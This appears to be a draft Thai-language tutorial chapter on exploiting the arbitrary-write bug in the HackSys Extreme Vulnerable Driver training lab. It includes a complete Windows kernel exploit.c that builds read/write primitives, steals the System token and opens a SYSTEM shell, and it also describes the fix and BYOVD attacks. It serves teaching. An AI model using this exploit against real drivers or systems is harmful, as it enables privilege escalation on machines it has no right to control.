---
title: "HEVD: Arbitrary Write"
order: 10
draft: true
description: Driver ที่ยอมเขียนอะไรก็ได้ ลงที่ไหนก็ได้ กับ exploit ที่ไม่มี shellcode สักตัว
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/cover.png
downloads:
  - name: win-hevd-arbitrary-write.zip
    url: /downloads/pwnbook/windows/win-hevd-arbitrary-write.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) เหมือนบทที่แล้วครับ

# บทนำ

[บทที่แล้ว](/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/) เราเหนื่อยกันพอสมควรเลยใช่ไหมครับ ต้องหา gadget, ปิด `SMEP`, เขียน shellcode แล้วยังต้องมานั่งซ่อม register ทีละตัวไม่ให้จอฟ้า

แต่ลองย้อนกลับไปดูบท [Introduction](/pwnbook/windows/kernel-fundamental/introduction-to-windows-kernel-exploitation/) สิครับ ตอนที่เราใช้ `WinDbg` ขโมย `Token` เราทำแค่ **อ่าน 8 bytes แล้วเขียน 8 bytes** ไม่ได้รัน code อะไรใน `Ring 0` เลย

> 🤔 "ถ้ามีบัคที่ให้เราอ่าน/เขียน memory ของ Kernel ได้ตรง ๆ ล่ะ ?"

ก็จบเลยครับ 555 ไม่ต้องมี shellcode ไม่ต้องสนใจ `SMEP` ไม่ต้องซ่อมอะไร และ บัคแบบนี้เรียกว่า **`Arbitrary Write`** หรือ **`Write-What-Where`**

exploit แบบที่แก้แค่ข้อมูลโดยไม่ยุ่งกับ control flow เลยแบบนี้ เค้าเรียกกันว่า **`Data-Only Attack`** ครับ

> [!NOTE]
> Lab ใช้ตัวเดิมจากบทที่แล้วได้เลยครับ (`sc start HEVD`)

----
# ช่องโหว่

source อยู่ในไฟล์ [ArbitraryWrite.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/ArbitraryWrite.c)

```c title="ArbitraryWrite.c (ตัดมาบางส่วน)" {3,4,12,14,15,17}
typedef struct _WRITE_WHAT_WHERE
{
    PULONG_PTR What;
    PULONG_PTR Where;
} WRITE_WHAT_WHERE, *PWRITE_WHAT_WHERE;

NTSTATUS
TriggerArbitraryWrite(_In_ PWRITE_WHAT_WHERE UserWriteWhatWhere)
{
    __try
    {
        ProbeForRead((PVOID)UserWriteWhatWhere, sizeof(WRITE_WHAT_WHERE), ...);   // [1]

        What = UserWriteWhatWhere->What;
        Where = UserWriteWhatWhere->Where;

        *(Where) = *(What);                                                       // [2]
    }
    ...
}
```

เราส่ง struct ที่มี pointer 2 ตัวเข้าไป แล้ว `Driver` ก็ทำ `*Where = *What` ให้ อ่าน 8 bytes จาก `What` ไปเขียนที่ `Where`

```text title="WinDbg"
HEVD!TriggerArbitraryWrite+0xa6:
488b03          mov     rax,qword ptr [rbx]         ; rax = *What
488907          mov     qword ptr [rdi],rax         ; *Where = rax
```

> [!IMPORTANT] ProbeForRead
> `ProbeForRead` / `ProbeForWrite` คือ function ที่ `Driver` ใช้เช็คว่า **address ที่ User ส่งมาอยู่ใน User space จริง ๆ** ถ้าเป็น address ของ `Kernel` มันจะ raise exception \
> ปัญหาคือ `[1]` เช็คแค่ **ตัว struct** ครับ ส่วน pointer 2 ตัวที่อยู่ข้างใน (`What` กับ `Where`) ไม่มีใครเช็คเลย เราจะใส่ address ของ `Kernel` ลงไปก็ได้

| | ค่า |
|:---|:---|
| ชื่อ device | `\\.\HackSysExtremeVulnerableDriver` |
| `IOCTL` code | `0x22200B` |

# 1 บัค ได้ 2 ท่า

ชื่อมันคือ `Arbitrary Write` ก็จริง แต่เพราะมันอ่านค่าจาก pointer ที่เราคุมด้วย เราเลยได้ `Arbitrary Read` แถมมาฟรี ๆ ครับ ขึ้นอยู่กับว่าเราเอา address ของ `Kernel` ไปใส่ฝั่งไหน

| | Arbitrary Read | Arbitrary Write |
|:---|:---|:---|
| `What` | address ใน Kernel | ตัวแปรของเรา |
| `Where` | ตัวแปรของเรา | address ใน Kernel |
| ผลลัพธ์ | ค่าใน Kernel ถูก copy มาให้เรา | ค่าของเราถูกเขียนลง Kernel |

```c
u64 read64(u64 addr) {                  // What = Kernel, Where = ของเรา
    u64 value = 0;
    www((u64 *)addr, &value);
    return value;
}

void write64(u64 addr, u64 value) {     // What = ของเรา, Where = Kernel
    www(&value, (u64 *)addr);
}
```

มี `read64` กับ `write64` แล้ว ที่เหลือก็เหมือนเรานั่งพิมพ์ `dq` กับ `eq` ใน `WinDbg` เลยครับ

# หา System ให้เจอ

ใน `WinDbg` เราใช้ `!process 0 0 System` หา `_EPROCESS` ของ `System` แต่ exploit ไม่มีคำสั่งนั้นให้ใช้ โชคดีที่ `Kernel` มีตัวแปร global ชื่อ **`PsInitialSystemProcess`** ที่เก็บ pointer ไปหา `_EPROCESS` ของ `System` ไว้ให้อยู่แล้วครับ และ มันเป็น symbol ที่ `ntoskrnl.exe` **export** ออกมาด้วย

เพราะฉะนั้นแล้วเราหา offset ของมันได้จากฝั่ง User เลย โดยโหลด `ntoskrnl.exe` เข้ามาใน Process เราเหมือนเป็น `DLL` ธรรมดาตัวนึง (ไม่ได้รันนะครับ แค่โหลดมาอ่าน export table)

```c
HMODULE user_nt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
u64 offset = (u64)GetProcAddress(user_nt, "PsInitialSystemProcess") - (u64)user_nt;
```

แล้วเอาไปบวกกับ base จริงของ `nt` ที่ได้จาก `EnumDeviceDrivers` เหมือนบทที่แล้ว

![windbg](/images/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/aw-windbg.png "PsInitialSystemProcess ชี้ไปที่ _EPROCESS ของ System")

`PsInitialSystemProcess` อยู่ที่ `nt + 0xd117e0` และ ค่าข้างในคือ `ffffb088f247d040` ซึ่งตรงกับที่ `!process 0 0 System` บอกเป๊ะ

# Exploit

```flow title="ขั้นตอนทั้งหมด (ทุกขั้นคือ read64 / write64)"
read64 | nt + PsInitialSystemProcess | ได้ `_EPROCESS` ของ `System`
read64 | System + 0x4b8 | ได้ `Token` ของ `System`
* read64 | ไล่ ActiveProcessLinks (+0x448) | วนไปจนเจอ `UniqueProcessId` (`+0x440`) = PID ของเรา
! write64 | _EPROCESS ของเรา + 0x4b8 | เขียน `Token` ของ `System` ลงไป
+ | เปิด `cmd.exe` | `SYSTEM`
```

```c title="exploit.c" {28,35,49,58,64,71}
// exploit.c : HEVD Arbitrary Write (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_ARBITRARY_WRITE 0x22200B

#define OFF_PID     0x440               // _EPROCESS.UniqueProcessId
#define OFF_LINKS   0x448               // _EPROCESS.ActiveProcessLinks
#define OFF_TOKEN   0x4b8               // _EPROCESS.Token

typedef unsigned long long u64;

typedef struct {
    u64 *What;                          // อ่านจากที่นี่
    u64 *Where;                         // เขียนไปที่นี่
} WRITE_WHAT_WHERE;

HANDLE hevd;

void www(u64 *what, u64 *where) {
    WRITE_WHAT_WHERE req = { what, where };
    DWORD ret;
    DeviceIoControl(hevd, IOCTL_ARBITRARY_WRITE, &req, sizeof(req), NULL, 0, &ret, NULL);
}

// [1] What = Kernel, Where = ตัวแปรของเรา  ->  Arbitrary Read
u64 read64(u64 addr) {
    u64 value = 0;
    www((u64 *)addr, &value);
    return value;
}

// [2] What = ตัวแปรของเรา, Where = Kernel  ->  Arbitrary Write
void write64(u64 addr, u64 value) {
    www(&value, (u64 *)addr);
}

int main(int argc, char **argv) {
    LPVOID drivers[1024];
    DWORD  needed;

    hevd = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                       GENERIC_READ | GENERIC_WRITE, 0, NULL,
                       OPEN_EXISTING, 0, NULL);
    if (hevd == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    // [3] base ของ Kernel + offset ของ PsInitialSystemProcess
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    u64 nt = (u64)drivers[0];

    HMODULE user_nt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    u64 offset = (u64)GetProcAddress(user_nt, "PsInitialSystemProcess") - (u64)user_nt;
    printf("[+] nt base                = %llx\n", nt);
    printf("[+] PsInitialSystemProcess = nt + 0x%llx\n", offset);

    // [4] อ่าน _EPROCESS และ Token ของ System
    u64 system_proc  = read64(nt + offset);
    u64 system_token = read64(system_proc + OFF_TOKEN);
    printf("[+] System _EPROCESS       = %llx\n", system_proc);
    printf("[+] System Token           = %llx\n", system_token);

    // [5] ไล่ ActiveProcessLinks หา _EPROCESS ของเรา
    u64 me = system_proc;
    while (read64(me + OFF_PID) != GetCurrentProcessId())
        me = read64(me + OFF_LINKS) - OFF_LINKS;
    printf("[+] our _EPROCESS          = %llx\n", me);
    printf("[+] our Token              = %llx\n", read64(me + OFF_TOKEN));

    // [6] เขียน 8 bytes
    write64(me + OFF_TOKEN, system_token & ~0xfULL);
    puts("[+] token replaced");

    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

![system](/images/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/aw-system.png "ไม่มี shellcode ไม่มี ROP")

`nt authority\system` ครับ ^^

ลองเทียบกับบทที่แล้วดู

| | Stack Buffer Overflow | Arbitrary Write |
|:---|:---|:---|
| รัน code ใน `Ring 0` | ใช่ (shellcode) | ไม่ |
| ต้อง bypass `SMEP` | ใช่ | ไม่ |
| ต้องหา gadget | ใช่ | ไม่ |
| ต้องซ่อม register / stack | ใช่ | ไม่ `Driver` return ตามปกติทุกครั้ง |
| เรียก `IOCTL` กี่ครั้ง | 1 | หลายสิบครั้ง (ครั้งละ 8 bytes) |
| โอกาสจอฟ้า | สูง | ต่ำ ถ้า address ถูก |

> [!TIP]
> นี่คือเหตุผลที่ exploit ของจริงในยุคนี้พยายาม **เปลี่ยนบัคอะไรก็ตามให้กลายเป็น `Arbitrary Read/Write` ก่อน** ครับ เพราะ mitigation ส่วนใหญ่ของ `Kernel` (`SMEP`, `kCFG`, `HVCI`) ออกแบบมาเพื่อกันการ **รัน code** แต่ท่านี้เราไม่ได้รันอะไรเลย แค่แก้ข้อมูล

> [!CAUTION]
> ถึงจะปลอดภัยกว่า แต่ถ้า `read64` / `write64` ไปโดน address ที่ไม่มีอยู่จริงใน `Kernel` ก็จอฟ้าเหมือนเดิมนะครับ `__try` / `__except` ใน `Driver` ช่วยไม่ได้ เพราะ fault ที่เกิดกับ address ฝั่ง `Kernel` ถือเป็นบัคของ `Kernel` เอง ไม่ใช่ exception ธรรมดา

# วิธีแก้

version ที่ปลอดภัยใน source ของ `HEVD` เองก็แค่เช็ค pointer ข้างในด้วยครับ

```c
ProbeForRead((PVOID)What, sizeof(PULONG_PTR), (ULONG)__alignof(UCHAR));
ProbeForWrite((PVOID)Where, sizeof(PULONG_PTR), (ULONG)__alignof(UCHAR));

*(Where) = *(What);
```

บัคแบบนี้เจอเยอะมากใน `Driver` ของ hardware จริง ๆ ครับ (โปรแกรมปรับไฟ RGB, โปรแกรม overclock, tool ของ mainboard ...) หลายตัวมี `IOCTL` ที่อ่าน/เขียน memory ให้ตรง ๆ เพราะคนเขียนคิดว่ามีแต่โปรแกรมของตัวเองที่จะเรียก และ เพราะ `Driver` พวกนี้มี signature ถูกต้อง attacker เลยชอบพกมันไปลงเองบนเครื่องเหยื่อด้วย ท่านี้มีชื่อเรียกว่า `BYOVD` (Bring Your Own Vulnerable Driver)

ไฟล์ทั้งหมดอยู่ใน `win-hevd-arbitrary-write.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
